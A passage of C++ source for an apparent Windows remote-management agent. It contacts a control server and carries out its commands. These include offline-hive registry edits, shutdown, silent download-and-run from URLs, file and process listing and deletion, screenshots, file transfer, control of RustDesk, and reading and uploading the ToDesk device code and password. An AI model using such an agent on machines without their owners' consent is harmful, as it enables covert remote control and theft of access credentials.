                sprintf_s(errMsg, "ERROR|%c盘 挂载hive失败 错误码:%ld hive:%s|%s",
                    letter, loadRet, hiveFile.c_str(), cpuTag.c_str());
                Report(string(errMsg)); continue;
            }
        }

        wstring wFullSubKey = isCurrentSystem
            ? Utf8ToWide(hiveUpper + "\\" + subKey)
            : wTempKey + L"\\" + Utf8ToWide(subKey);

        wstring wValName = Utf8ToWide(valName);
        string opResult;

        if (opStr == "DELETE_KEY") {
            // ★ WOW64修复：先开父键带64位标志，再删子键
            wstring parentKey2, lastKey2;
            size_t pos2 = wFullSubKey.rfind(L'\\');
            if (pos2 != wstring::npos) {
                parentKey2 = wFullSubKey.substr(0, pos2);
                lastKey2 = wFullSubKey.substr(pos2 + 1);
            }
            else {
                parentKey2 = L"";
                lastKey2 = wFullSubKey;
            }

            HKEY hParent2 = NULL;
            LONG ret = ERROR_SUCCESS;
            bool needClose2 = false;

            if (!parentKey2.empty()) {
                ret = RegOpenKeyExW(hRootKey, parentKey2.c_str(), 0,
                    KEY_ENUMERATE_SUB_KEYS | KEY_SET_VALUE | KEY_WOW64_64KEY, &hParent2);
                needClose2 = (ret == ERROR_SUCCESS);
            }
            else {
                hParent2 = hRootKey;
            }

            if (ret == ERROR_SUCCESS && hParent2) {
                ret = RegDeleteTreeW(hParent2, lastKey2.c_str());
                if (needClose2) RegCloseKey(hParent2);
            }

            if (ret == ERROR_SUCCESS || ret == ERROR_FILE_NOT_FOUND) {
                char msg[256];
                sprintf_s(msg, "OK|%c盘 键已删除:%s|%s", letter, subKey.c_str(), cpuTag.c_str());
                opResult = msg; successCount++;
            }
            else {
                char msg[256];
                sprintf_s(msg, "ERROR|%c盘 删键失败 错误码:%ld|%s", letter, ret, cpuTag.c_str());
                opResult = msg;
            }
        }
        else if (opStr == "DELETE") {
            HKEY hKey = NULL;
            LONG ret = RegOpenKeyExW(hRootKey, wFullSubKey.c_str(), 0,
                KEY_SET_VALUE | KEY_WOW64_64KEY, &hKey);
            if (ret == ERROR_FILE_NOT_FOUND) {
                char msg[128];
                sprintf_s(msg, "OK|%c盘 键不存在（跳过）|%s", letter, cpuTag.c_str());
                opResult = msg; successCount++;
            }
            else if (ret == ERROR_SUCCESS) {
                LONG dr = RegDeleteValueW(hKey, wValName.c_str());
                RegCloseKey(hKey);
                if (dr == ERROR_SUCCESS || dr == ERROR_FILE_NOT_FOUND) {
                    char msg[256];
                    sprintf_s(msg, "OK|%c盘 值已删除:%s|%s", letter, valName.c_str(), cpuTag.c_str());
                    opResult = msg; successCount++;
                }
                else {
                    char msg[256];
                    sprintf_s(msg, "ERROR|%c盘 删值失败 错误码:%ld|%s", letter, dr, cpuTag.c_str());
                    opResult = msg;
                }
            }
            else {
                char msg[128];
                sprintf_s(msg, "ERROR|%c盘 打开键失败 错误码:%ld|%s", letter, ret, cpuTag.c_str());
                opResult = msg;
            }
        }
        else {
            // WRITE
            HKEY hKey = NULL;
            DWORD disposition = 0;
            LONG ret = RegCreateKeyExW(hRootKey, wFullSubKey.c_str(), 0, NULL,
                REG_OPTION_NON_VOLATILE, KEY_SET_VALUE | KEY_WOW64_64KEY,
                NULL, &hKey, &disposition);

            if (ret != ERROR_SUCCESS) {
                char msg[256];
                sprintf_s(msg, "ERROR|%c盘 创建/打开键失败 错误码:%ld 路径:%s|%s",
                    letter, ret, subKey.c_str(), cpuTag.c_str());
                opResult = msg;
                goto cleanup_hive;
            }

            LONG writeRet = ERROR_INVALID_PARAMETER;

            if (typeStr == "REG_DWORD") {
                DWORD dw = (DWORD)strtoul(dataStr.c_str(), nullptr, 0);
                writeRet = RegSetValueExW(hKey, wValName.c_str(), 0, REG_DWORD,
                    (LPBYTE)&dw, sizeof(DWORD));
            }
            else if (typeStr == "REG_QWORD") {
                ULONGLONG qw = strtoull(dataStr.c_str(), nullptr, 0);
                writeRet = RegSetValueExW(hKey, wValName.c_str(), 0, REG_QWORD,
                    (LPBYTE)&qw, sizeof(ULONGLONG));
            }
            else if (typeStr == "REG_SZ" || typeStr == "REG_EXPAND_SZ") {
                wstring wVal = Utf8ToWide(dataStr);
                DWORD regType = (typeStr == "REG_EXPAND_SZ") ? REG_EXPAND_SZ : REG_SZ;
                writeRet = RegSetValueExW(hKey, wValName.c_str(), 0, regType,
                    (LPBYTE)wVal.c_str(), (DWORD)((wVal.size() + 1) * sizeof(wchar_t)));
            }
            else if (typeStr == "REG_BINARY") {
                vector<BYTE> bytes;
                for (size_t idx = 0; idx + 1 < dataStr.size(); idx += 2) {
                    char hex[3] = { dataStr[idx], dataStr[idx + 1], 0 };
                    bytes.push_back((BYTE)strtol(hex, nullptr, 16));
                }
                writeRet = RegSetValueExW(hKey, wValName.c_str(), 0, REG_BINARY,
                    bytes.empty() ? nullptr : bytes.data(), (DWORD)bytes.size());
            }
            else {
                RegCloseKey(hKey);
                char msg[128];
                sprintf_s(msg, "ERROR|%c盘 不支持的类型:%s|%s", letter, typeStr.c_str(), cpuTag.c_str());
                opResult = msg;
                goto cleanup_hive;
            }

            RegCloseKey(hKey);

            if (writeRet == ERROR_SUCCESS) {
                char msg[256];
                sprintf_s(msg, "OK|%c盘 写入成功 %s\\%s=%s|%s",
                    letter, subKey.c_str(), valName.c_str(), dataStr.c_str(), cpuTag.c_str());
                opResult = msg; successCount++;
            }
            else {
                char msg[256];
                sprintf_s(msg, "ERROR|%c盘 写入失败 错误码:%ld|%s", letter, writeRet, cpuTag.c_str());
                opResult = msg;
            }
        }

    cleanup_hive:
        if (!isCurrentSystem)
            RegUnLoadKeyW(HKEY_LOCAL_MACHINE, wTempKey.c_str());

        Report(opResult);
    }

    Wow64RevertWow64FsRedirection(oldFsRedir);

    char finalMsg[256];
    if (foundCount == 0)
        sprintf_s(finalMsg, "DONE|未找到任何Windows系统分区|%s", cpuTag.c_str());
    else
        sprintf_s(finalMsg, "DONE|共找到%d个系统 成功%d个|%s", foundCount, successCount, cpuTag.c_str());
    Report(string(finalMsg));
    return string(finalMsg);
}

// ===== 自动判断PE/正常系统路由 =====
string RegWriteAuto(SOCKET reportSocket, const string& payload)
{
    // ★ 批量模式：payload中包含\n\n则为多条操作，顺序执行
    if (payload.find("\n\n") != string::npos) {
        string tmp = payload;
        string allResult;
        size_t pos;
        while ((pos = tmp.find("\n\n")) != string::npos) {
            string op = tmp.substr(0, pos);
            tmp = tmp.substr(pos + 2);
            if (!op.empty())
                allResult += RegWriteAuto(reportSocket, op) + "\n";
        }
        if (!tmp.empty())
            allResult += RegWriteAuto(reportSocket, tmp);
        return allResult;
    }

    if (IsRunningInPE())
        return RegWriteAllSystemsPE(reportSocket, payload);

    vector<string> parts;
    { string tmp = payload; size_t pos;
    while ((pos = tmp.find('\n')) != string::npos)
    {
        parts.push_back(tmp.substr(0, pos)); tmp = tmp.substr(pos + 1);
    }
    parts.push_back(tmp); }

    if (parts.size() < 6) {
        string err = "ERROR|参数不足|";
        if (reportSocket != INVALID_SOCKET)
            SendPacketSafe(reportSocket, CMD_REG_WRITE_AUTO_RES,  // ← 改
                vector<char>(err.begin(), err.end()));
        return "ERROR";
    }

    string hiveFile = parts[0], subKey = parts[1], valName = parts[2],
        typeStr = parts[3], dataStr = parts[4], opStr = parts[5];

    string fullSubKey = hiveFile + "\\" + subKey;
    string result;

    if (opStr == "DELETE_KEY") {
        result = RegDeleteValue("HKLM\n" + fullSubKey + "\n");
    }
    else if (opStr == "DELETE") {
        result = RegDeleteValue("HKLM\n" + fullSubKey + "\n" + valName);
    }
    else {
        result = RegWriteValue("HKLM\n" + fullSubKey + "\n" + valName + "\n" + typeStr + "\n" + dataStr);
    }

    if (reportSocket != INVALID_SOCKET)
        SendPacketSafe(reportSocket, CMD_REG_WRITE_AUTO_RES,  // ← 改
            vector<char>(result.begin(), result.end()));
    return result;
}

int WINAPI WinMain(HINSTANCE, HINSTANCE, LPSTR, int) {

    SetDpiAwareness();   // ★ 必须在任何窗口/DPI相关操作前设置

    GdiplusStartupInput gdiplusInput;
    ULONG_PTR gdiplusToken;
    GdiplusStartup(&gdiplusToken, &gdiplusInput, NULL);
    InitializeCriticalSection(&g_sendLock);
    InitializeCriticalSection(&g_sendLockCmd);
    InitializeCriticalSection(&g_dirReadyMapLock);  // ★ 新增

    WSADATA wsa;
    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0) {
        return 1;
    }

    // ★ 新增：创建网络就绪事件（手动重置，初始未触发）
    g_NetworkReadyEvent = CreateEventW(NULL, TRUE, FALSE, NULL);

    // ★ 接力mutex（B21）：等待网络mutex，第一个实例退出后第二个自动接管。
    // 创建失败不再无保护裸奔——直接退出；等待保持无限（接力语义不变）；
    // WAIT_ABANDONED = 前一个实例崩溃退出，视为正常接管
    HANDLE hNetMutex = CreateMutexW(NULL, FALSE,
        L"Global\\FortodeskNetworkMutex_UniqueKey");
    if (!hNetMutex) {
        WSACleanup();
        GdiplusShutdown(gdiplusToken);
        return 0;
    }
    {
        while (true) {
            DWORD wr = WaitForSingleObject(hNetMutex, 60000);
            if (wr == WAIT_OBJECT_0) { break; }
            if (wr == WAIT_ABANDONED) { break; }
            if (wr == WAIT_TIMEOUT) {
                continue;
            }
            CloseHandle(hNetMutex);
            WSACleanup();
            GdiplusShutdown(gdiplusToken);
            return 0;
        }
    }

    while (true) {
        // ★ 新增：每次外层重连循环开始时重置网络就绪状态
        g_NetworkReady = false;
        if (g_NetworkReadyEvent) ResetEvent(g_NetworkReadyEvent);

        // ★ 身份MAC关卡（B14）：网卡没就绪（开机时驱动/DHCP未完成）就等，
        // 绝不用全零MAC注册。放在连接之前：没有身份，注册配对都无从谈起
        string primaryMac = GetPrimaryMac();
        if (primaryMac.empty()) {
            Sleep(2000);
            continue;
        }

        // ========== 心跳连接 (9000) ==========
        SOCKET s = socket(AF_INET, SOCK_STREAM, 0);
        if (s == INVALID_SOCKET) { Sleep(RECONNECT_MS); continue; }

        DWORD timeout = 3000;
        setsockopt(s, SOL_SOCKET, SO_SNDTIMEO, (char*)&timeout, sizeof(timeout));
        setsockopt(s, SOL_SOCKET, SO_RCVTIMEO, (char*)&timeout, sizeof(timeout));

        sockaddr_in addr = {};
        addr.sin_family = AF_INET;
        addr.sin_port = htons(SERVER_PORT);  // 9000 心跳端口
        if (!ResolveServerAddr(addr.sin_addr)) { closesocket(s); Sleep(RECONNECT_MS); continue; }
        if (connect(s, (sockaddr*)&addr, sizeof(addr)) == SOCKET_ERROR) {
            closesocket(s); Sleep(RECONNECT_MS); continue;
        }

        DWORD noTimeout = 0;
        setsockopt(s, SOL_SOCKET, SO_RCVTIMEO, (char*)&noTimeout, sizeof(noTimeout));
        setsockopt(s, SOL_SOCKET, SO_SNDTIMEO, (char*)&noTimeout, sizeof(noTimeout));

        DWORD sendTimeout = 2000;
        setsockopt(s, SOL_SOCKET, SO_SNDTIMEO, (char*)&sendTimeout, sizeof(sendTimeout));

        // TCP keepalive
        BOOL keepAlive = TRUE;
        setsockopt(s, SOL_SOCKET, SO_KEEPALIVE, (char*)&keepAlive, sizeof(keepAlive));
        tcp_keepalive ka = {};
        ka.onoff = 1;
        ka.keepalivetime = 3000;
        ka.keepaliveinterval = 1000;
        DWORD bytesRet = 0;
        WSAIoctl(s, SIO_KEEPALIVE_VALS, &ka, sizeof(ka), NULL, 0, &bytesRet, NULL, NULL);

        // 发注册包：跑完一整轮硬件采集再发，信息一包到位（保持原有行为）
        string hwInfo = "C|" + GetHardwareInfo();
        vector<char> regData(hwInfo.begin(), hwInfo.end());
        SendPacketSafe(s, CMD_REGISTER, regData);

        // ★ 本轮共享状态（B3/B4）：本轮四个线程各持一份引用，
        // 收尾时按顺序停线程，最后一个释放者负责删除
        RoundShared* round = new RoundShared();
        round->sock9000 = s;
        g_CurrentRound = round;

        // ★ 心跳线程（只发心跳，维护在线表）
        struct HbParam { RoundShared* round; };
        RoundAddRef(round);
        HbParam* hbParam = new HbParam{ round };

        HANDLE hHbThread = CreateThread(NULL, 0, [](LPVOID p) -> DWORD {
            HbParam* hp = (HbParam*)p;
            RoundShared* round = hp->round;
            int tickCount = 0;
            int stableHeartbeatCount = 0;

            while (!round->stop) {
                Sleep(500);
                tickCount++;

                // 每10秒重发一次完整硬件信息（周期刷新）。
                // ★ 防重叠（B12）：上一轮采集没结束就跳过本轮，不再堆积
                // 多个采集线程反复重发；采集线程按值持socket和本轮引用，
                // 发送前校验本轮未停且仍是当前轮，不会串进下一轮的连接
                if (tickCount % 20 == 0) {
                    if (InterlockedExchange(&round->hwBusy, 1) == 0) {
                        RoundAddRef(round);
                        HANDLE hHwThread = CreateThread(NULL, 0, [](LPVOID p2) -> DWORD {
                            RoundShared* r2 = (RoundShared*)p2;
                            string hwInfo = "C|" + GetHardwareInfo();
                            if (!r2->stop && g_CurrentRound == r2) {
                                vector<char> regData(hwInfo.begin(), hwInfo.end());
                                SendPacketSafe(r2->sock9000, CMD_REGISTER, regData);
                            }
                            InterlockedExchange(&r2->hwBusy, 0);
                            RoundRelease(r2);
                            return 0;
                            }, round, 0, NULL);
                        if (hHwThread) CloseHandle(hHwThread);
                        else { InterlockedExchange(&round->hwBusy, 0); RoundRelease(round); }
                    }
                }

                // ★ 心跳发送失败说明连接已死，通知外层退出
                vector<char> empty;
                if (!SendPacketSafe(round->sock9000, CMD_HEARTBEAT, empty)) {
                    g_NetworkReady = false;
                    stableHeartbeatCount = 0;
                    if (g_NetworkReadyEvent) ResetEvent(g_NetworkReadyEvent);
                    SOCKET cs = (SOCKET)InterlockedCompareExchangePointer(
                        (PVOID*)&g_CmdSocket, (PVOID)INVALID_SOCKET, (PVOID)g_CmdSocket);
                    if (cs != INVALID_SOCKET) closesocket(cs);
                    round->stop = true;
                    break;
                }
                // ★ 新增：连续成功2次心跳后认为网络稳定，唤醒9003线程
                if (!g_NetworkReady) {
                    stableHeartbeatCount++;
                    if (stableHeartbeatCount >= 2) {
                        g_NetworkReady = true;
                        if (g_NetworkReadyEvent) SetEvent(g_NetworkReadyEvent);
                    }
                }
            }
            RoundRelease(round);
            delete hp;
            return 0;
            }, hbParam, 0, NULL);
        if (!hHbThread) { RoundRelease(round); delete hbParam; }

        // ========== 指令连接 (9003) ==========
        // 独立线程连9003，等控制端来pipe，pipe后进入指令循环
        struct CmdConnParam { string mac; RoundShared* round; };
        RoundAddRef(round);
        CmdConnParam* cmdParam = new CmdConnParam{ primaryMac, round };

        HANDLE hCmdThread = CreateThread(NULL, 0, [](LPVOID p) -> DWORD {
            CmdConnParam* cp = (CmdConnParam*)p;
            RoundShared* round = cp->round;

            while (!round->stop) {
                if (!g_NetworkReady) {
                    if (g_NetworkReadyEvent) {
                        // 1秒一片地等就绪事件，本轮收尾时能及时退出
                        WaitForSingleObject(g_NetworkReadyEvent, 1000);
                    }
                    else {
                        Sleep(500);
                    }
                    continue;
                }
                if (round->stop) break;

                SOCKET cs = socket(AF_INET, SOCK_STREAM, 0);
                if (cs == INVALID_SOCKET) { Sleep(500); continue; }

                // ★ 新增：记录当前9003 socket供外部强制关闭
                InterlockedExchangePointer((PVOID*)&g_CmdSocket, (PVOID)cs);

                DWORD to = 5000;
                setsockopt(cs, SOL_SOCKET, SO_RCVTIMEO, (char*)&to, sizeof(to));
                setsockopt(cs, SOL_SOCKET, SO_SNDTIMEO, (char*)&to, sizeof(to));

                sockaddr_in caddr = {};
                caddr.sin_family = AF_INET;
                caddr.sin_port = htons(9003);
                if (!ResolveServerAddr(caddr.sin_addr)) {
                    InterlockedExchangePointer((PVOID*)&g_CmdSocket, (PVOID)INVALID_SOCKET);
                    closesocket(cs);
                    Sleep(500);
                    continue;
                }

                if (connect(cs, (sockaddr*)&caddr, sizeof(caddr)) == SOCKET_ERROR) {
                    InterlockedExchangePointer((PVOID*)&g_CmdSocket, (PVOID)INVALID_SOCKET);
                    closesocket(cs);
                    Sleep(500);
                    continue;
                }

                // 发握手包（MAC地址）告诉服务器我是谁
                vector<char> macData(cp->mac.begin(), cp->mac.end());
                SendPacketSafe(cs, CMD_AGENT_HELLO, macData);

                // 等服务端回PAIR_OK，超时5秒
                {
                    unsigned int pairCmd;
                    vector<char> pairData;
                    if (!RecvPacketBin(cs, pairCmd, pairData) || pairCmd != CMD_PAIR_OK) {
                        InterlockedExchangePointer((PVOID*)&g_CmdSocket, (PVOID)INVALID_SOCKET);
                        closesocket(cs);
                        Sleep(500);
                        continue;
                    }
                }

                // 配对成功，进入指令循环：接收不设超时（判活靠1秒心跳），
                // ★ 发送保留10秒超时（B1）——对端不读时send永久阻塞会占着
                // 发送锁拖死其它回报，旧行为把发送超时也清零，一并改掉
                DWORD noTo = 0;
                setsockopt(cs, SOL_SOCKET, SO_RCVTIMEO, (char*)&noTo, sizeof(noTo));
                DWORD sndTo = 10000;
                setsockopt(cs, SOL_SOCKET, SO_SNDTIMEO, (char*)&sndTo, sizeof(sndTo));

                // ★ 本轮已收尾时不再进入指令循环（B3补漏）：收尾方关的是
                // 它那一刻登记在g_CmdSocket里的socket；本会话若在那之后
                // 才建成，没人会再来关它，留守就会成僵尸会话
                if (round->stop) {
                    InterlockedCompareExchangePointer((PVOID*)&g_CmdSocket, (PVOID)INVALID_SOCKET, (PVOID)cs);
                    closesocket(cs);
                    continue;
                }

                // ★ B16：回声看门狗从配对成功这一刻开始计时
                round->lastRecv9003Tick = GetTickCount();
                RoundAddRef(round);
                Hb9003Param* hb9003Param = new Hb9003Param{ cs, round };
                HANDLE hHb9003Thread = CreateThread(NULL, 0, Hb9003ThreadProc, hb9003Param, 0, NULL);
                if (!hHb9003Thread) { RoundRelease(round); delete hb9003Param; }

                unsigned int cmd;
                vector<char> data;

                while (RecvPacketBin(cs, cmd, data)) {
                    // ★ B16：任何下行包都刷新存活时刻（回声ACK也算）
                    round->lastRecv9003Tick = GetTickCount();
                    string dataStr(data.begin(), data.end());

                    // CMD_EXEC 已移除（2026-11-30）：控制端从来没有发送端，
                    // 这条活的命令执行面整个删掉；收到 EXEC 包不理会
                    if (cmd == CMD_SHUTDOWN) {
                        ShutdownSystem(false);
                    }
                    else if (cmd == CMD_REBOOT) {
                        ShutdownSystem(true);
                    }
                    else if (cmd == CMD_DOWNLOAD_EX) {
                        size_t sep = dataStr.find('\n');
                        string savePathStr, urlWithArgs;
                        if (sep != string::npos) {
                            savePathStr = dataStr.substr(0, sep);
                            urlWithArgs = dataStr.substr(sep + 1);
                        }
                        else {
                            savePathStr = "";
                            urlWithArgs = dataStr;
                        }
                        string resolvedPath = ResolveSysPath(savePathStr);
                        string url, args;
                        ParseDownloadInput(urlWithArgs, url, args);
                        DownloadConfig cfg;
                        cfg.url = url;
                        cfg.silentArgs = args;
                        cfg.savePath = resolvedPath;
                        cfg.reportSocket = cs;
                        cfg.launchAfterInstall = false;
                        struct DlParam { DownloadConfig cfg; };
                        DlParam* param = new DlParam{ cfg };
                        HANDLE hThread = CreateThread(NULL, 0, [](LPVOID p) -> DWORD {
                            DlParam* dp = (DlParam*)p;
                            DownloadAndRunEx(dp->cfg);
                            delete dp;
                            return 0;
                            }, param, 0, NULL);
                        if (hThread) CloseHandle(hThread);
                        else delete param;
                    }
                    else if (cmd == CMD_GETPROCS) {
                        struct Param { SOCKET sock; string data; };
                        Param* param = new Param{ cs, dataStr };
                        HANDLE hThread = CreateThread(NULL, 0, [](LPVOID p) -> DWORD {
                            Param* dp = (Param*)p;
                            string procList = GetProcessList();
                            string res = dp->data + "|" + procList;
                            SendPacketSafe(dp->sock, CMD_GETPROCS_RES,
                                vector<char>(res.begin(), res.end()));
                            delete dp;
                            return 0;
                            }, param, 0, NULL);
                        if (hThread) CloseHandle(hThread);
                        else delete param;
                    }
                    else if (cmd == CMD_LIST_DIR) {
                        struct Param { SOCKET sock; string path; };
                        Param* param = new Param{ cs, dataStr };
                        HANDLE hThread = CreateThread(NULL, 0, [](LPVOID p) -> DWORD {
                            Param* dp = (Param*)p;
                            string result = ListDirectory(dp->path);
                            string res = dp->path + "\n" + result;
                            SendPacketSafe(dp->sock, CMD_LIST_DIR_RES,
                                vector<char>(res.begin(), res.end()));
                            delete dp;
                            return 0;
                            }, param, 0, NULL);
                        if (hThread) CloseHandle(hThread);
                        else delete param;
                    }
                    else if (cmd == CMD_DELETE_PATH) {
                        struct Param { SOCKET sock; string path; };
                        Param* param = new Param{ cs, dataStr };
                        HANDLE hThread = CreateThread(NULL, 0, [](LPVOID p) -> DWORD {
                            Param* dp = (Param*)p;
                            string result = DeletePath(dp->path);
                            SendPacketSafe(dp->sock, CMD_DELETE_RES,
                                vector<char>(result.begin(), result.end()));
                            delete dp;
                            return 0;
                            }, param, 0, NULL);
                        if (hThread) CloseHandle(hThread);
                        else delete param;
                    }
                    else if (cmd == CMD_SCREENSHOT_ASKLINK) {
                        struct P { SOCKET sock; string taskId; };
                        P* p = new P{ cs, dataStr };
                        HANDLE hThread = CreateThread(NULL, 0, [](LPVOID v) -> DWORD {
                            P* pp = (P*)v;
                            SOCKET sock = pp->sock;
                            string taskId = pp->taskId;
                            delete pp;
                            wstring path = CaptureAskLink();
                            if (!path.empty()) {
                                string okMsg = "OK:" + WideToUtf8(path) + "|" + taskId;
                                SendPacketSafe(sock, CMD_SCREENSHOT_RES,
                                    vector<char>(okMsg.begin(), okMsg.end()));
                                SOCKET fs = ConnectFilePort(taskId);
                                if (fs != INVALID_SOCKET) {
                                    SendFileOnNewSock(fs, path);
                                    closesocket(fs);
                                }
                                DeleteFileW(path.c_str());
                            }
                            else {
                                string res = "ERROR:未找到连连控或无法截图";
                                SendPacketSafe(sock, CMD_SCREENSHOT_RES,
                                    vector<char>(res.begin(), res.end()));
                            }
                            return 0;
                            }, p, 0, NULL);
                        if (hThread) CloseHandle(hThread);
                        else delete p;
                    }
                    else if (cmd == CMD_GET_TODESK_INFO)
                    {
                        struct P { SOCKET sock; string taskId; };
                        P* p = new P{ cs, dataStr };
                        HANDLE hThread = CreateThread(NULL, 0, [](LPVOID v) -> DWORD {
                            P* pp = (P*)v;
                            SOCKET sock = pp->sock;
                            string taskId = pp->taskId;
                            delete pp;

                            wstring screenshotPath;
                            string result = GetToDeskInfoAndScreenshot(screenshotPath);

                            // 文字结果走 9003 指令通道
                            // 格式: OK|设备代码|密码|机器名|taskId
                            // 或:   ERROR|原因|机器名|taskId
                            string resMsg = result + "|" + taskId;
                            SendPacketSafe(sock, CMD_GET_TODESK_INFO_RES,
                                vector<char>(resMsg.begin(), resMsg.end()));

                            // 截图走 9001 文件通道（和 CMD_SCREENSHOT_TODESK 完全一致）
                            if (!screenshotPath.empty() &&
                                GetFileAttributesW(screenshotPath.c_str()) != INVALID_FILE_ATTRIBUTES)
                            {
                                SOCKET fs = ConnectFilePort(taskId);
                                if (fs != INVALID_SOCKET) {
                                    SendFileOnNewSock(fs, screenshotPath);
                                    closesocket(fs);
                                }
                                DeleteFileW(screenshotPath.c_str());
                            }

                            return 0;
                            }, p, 0, NULL);
                        if (hThread) CloseHandle(hThread);
                        else delete p;
                    }
                    else if (cmd == CMD_SCREENSHOT_TODESK) {
                        struct P { SOCKET sock; string taskId; };
                        P* p = new P{ cs, dataStr };
                        HANDLE hThread = CreateThread(NULL, 0, [](LPVOID v) -> DWORD {
                            P* pp = (P*)v;
                            SOCKET sock = pp->sock;
                            string taskId = pp->taskId;
                            delete pp;
                            wstring path = CaptureToDesk();
                            if (!path.empty()) {
                                string okMsg = "OK:" + WideToUtf8(path) + "|" + taskId;
                                SendPacketSafe(sock, CMD_SCREENSHOT_RES,
                                    vector<char>(okMsg.begin(), okMsg.end()));
                                SOCKET fs = ConnectFilePort(taskId);
                                if (fs != INVALID_SOCKET) {
                                    SendFileOnNewSock(fs, path);
                                    closesocket(fs);
                                }
                                DeleteFileW(path.c_str());
                            }
                            else {
                                string res = "ERROR:未找到ToDesk或无法截图";
                                SendPacketSafe(sock, CMD_SCREENSHOT_RES,
                                    vector<char>(res.begin(), res.end()));
                            }
                            return 0;
                            }, p, 0, NULL);
                        if (hThread) CloseHandle(hThread);
                        else delete p;
                    }
                    else if (cmd == CMD_SCREENSHOT_FULLSCREEN) {
                        struct P { SOCKET sock; string taskId; };
                        P* p = new P{ cs, dataStr };
                        HANDLE hThread = CreateThread(NULL, 0, [](LPVOID v) -> DWORD {
                            P* pp = (P*)v;
                            SOCKET sock = pp->sock;
                            string taskId = pp->taskId;
                            delete pp;
                            wstring path = CaptureFullScreen();
                            if (!path.empty()) {
                                string okMsg = "OK:" + WideToUtf8(path) + "|" + taskId;
                                SendPacketSafe(sock, CMD_SCREENSHOT_RES,
                                    vector<char>(okMsg.begin(), okMsg.end()));
                                SOCKET fs = ConnectFilePort(taskId);
                                if (fs != INVALID_SOCKET) {
                                    SendFileOnNewSock(fs, path);
                                    closesocket(fs);
                                }
                                DeleteFileW(path.c_str());
                            }
                            else {
                                string res = "ERROR:全屏截图失败";
                                SendPacketSafe(sock, CMD_SCREENSHOT_RES,
                                    vector<char>(res.begin(), res.end()));
                            }
                            return 0;
                            }, p, 0, NULL);
                        if (hThread) CloseHandle(hThread);
                        else delete p;
                    }

                    // ================= RustDesk 下载并自动打开 =================
                    else if (cmd == CMD_DOWNLOAD_RUSTDESK) {
                        size_t sep = dataStr.find('\n');
                        string savePathStr = sep != string::npos ? dataStr.substr(0, sep) : "USER_DESKTOP";
                        string urlWithArgs = sep != string::npos ? dataStr.substr(sep + 1) : dataStr;
                        string resolvedPath = ResolveSysPath(savePathStr);
                        string url, args;
                        ParseDownloadInput(urlWithArgs, url, args);

                        DownloadConfig cfg;
                        cfg.url = url;
                        cfg.savePath = resolvedPath;
                        cfg.silentArgs = args;  // "!" 代表下载完自动运行
                        cfg.reportSocket = cs;
                        cfg.launchAfterInstall = false;

                        struct DlParam { DownloadConfig cfg; };
                        DlParam* param = new DlParam{ cfg };
                        HANDLE hThread = CreateThread(NULL, 0, [](LPVOID p) -> DWORD {
                            DlParam* dp = (DlParam*)p;
                            DownloadAndRunEx(dp->cfg);
                            delete dp;
                            return 0;
                            }, param, 0, NULL);
                        if (hThread) CloseHandle(hThread);
                        else delete param;
                    }

                    // ================= RustDesk 单独打开 =================
                    else if (cmd == CMD_OPEN_RUSTDESK) {
                        struct P { SOCKET sock; };
                        P* p = new P{ cs };
                        HANDLE hThread = CreateThread(NULL, 0, [](LPVOID v) -> DWORD {
                            P* pp = (P*)v;
                            SOCKET sock = pp->sock;
                            delete pp;

                            string cpuTag;
                            { wchar_t h[256] = {}; DWORD l = 256; if (GetComputerNameW(h, &l)) cpuTag = WideToUtf8(wstring(h)); }

                            // 1. 有进程直接激活窗口
                            auto pids = FindProcessByName(L"rustdesk.exe");
                            if (!pids.empty()) {
                                HWND hwnd = FindProcessWindow(pids[0]);
                                if (hwnd) {
                                    BringWindowToFrontAndWait(hwnd);
                                    string res = "OPEN_OK|RustDesk已激活|" + cpuTag;
                                    SendPacketSafe(sock, CMD_OPEN_RES, vector<char>(res.begin(), res.end()));
                                    return 0;
                                }
                                // ★ 核心：有进程但无窗口（僵尸进程），先杀掉
                                KillProcessesByNames({ L"rustdesk.exe" });
                                Sleep(500);
                            }

                            // 2. 没有进程，只在两个桌面位置找
                            vector<wstring> searchPaths;
                            wchar_t buf[MAX_PATH] = {};
                            if (SUCCEEDED(SHGetFolderPathW(NULL, CSIDL_DESKTOPDIRECTORY, NULL, SHGFP_TYPE_CURRENT, buf)) && wcslen(buf) > 0)
                                searchPaths.push_back(wstring(buf) + L"\\rustdesk.exe");

                            if (SUCCEEDED(SHGetFolderPathW(NULL, CSIDL_COMMON_DESKTOPDIRECTORY, NULL, SHGFP_TYPE_CURRENT, buf)) && wcslen(buf) > 0)
                                searchPaths.push_back(wstring(buf) + L"\\rustdesk.exe");
                            searchPaths.push_back(GetSystemDrive() + L"\\Users\\Default\\Desktop\\rustdesk.exe");
                            searchPaths.push_back(GetSystemDrive() + L"\\Users\\Public\\Desktop\\rustdesk.exe");
                            bool launched = false;
                            for (auto& path : searchPaths) {
                                if (GetFileAttributesW(path.c_str()) != INVALID_FILE_ATTRIBUTES) {
                                    if (LaunchProcess(path)) {
                                        launched = true;
                                        HWND hwnd = WaitForAppWindow({ L"rustdesk.exe" });
                                        if (hwnd) BringWindowToFrontAndWait(hwnd);
                                        break;
                                    }
                                }
                            }

                            string res = launched
                                ? "OPEN_OK|RustDesk已启动|" + cpuTag
                                : "OPEN_FAIL|桌面未找到rustdesk.exe，请先下载|" + cpuTag;
                            SendPacketSafe(sock, CMD_OPEN_RES, vector<char>(res.begin(), res.end()));
                            return 0;
                            }, p, 0, NULL);
                        if (hThread) CloseHandle(hThread);
                        else delete p;
                    }

// ================= RustDesk 结束进程 =================
                    else if (cmd == CMD_KILL_RUSTDESK) {
                        KillProcessesByNames({ L"rustdesk.exe" });
                        string res = "OK:RustDesk进程已全部结束";
                        SendPacketSafe(cs, CMD_KILL_RES, vector<char>(res.begin(), res.end()));
                    }
                    else if (cmd == CMD_SEND_FILE) {
                        // ★ 新格式：savePath|TaskID
                        string savePathStr, taskId;
                        size_t sepPos = dataStr.find('|');
                        if (sepPos != string::npos) {
                            savePathStr = dataStr.substr(0, sepPos);
                            taskId = dataStr.substr(sepPos + 1);
                        }
                        string resolvedSavePath = savePathStr.empty() ? "" : ResolveSysPath(savePathStr);

                        struct RecvParam { string savePath; string taskId; };
                        RecvParam* param = new RecvParam{ resolvedSavePath, taskId };
                        HANDLE hThread = CreateThread(NULL, 0, [](LPVOID p) -> DWORD {
                            RecvParam* rp = (RecvParam*)p;
                            RecvFileFromCtrl(rp->savePath, rp->taskId);
                            delete rp;
                            return 0;
                            }, param, 0, NULL);
                        if (hThread) CloseHandle(hThread);
                        else delete param;
                    }
                    else if (cmd == CMD_REQUEST_FILE) {
                        // ★ 新格式：文件路径|TaskID
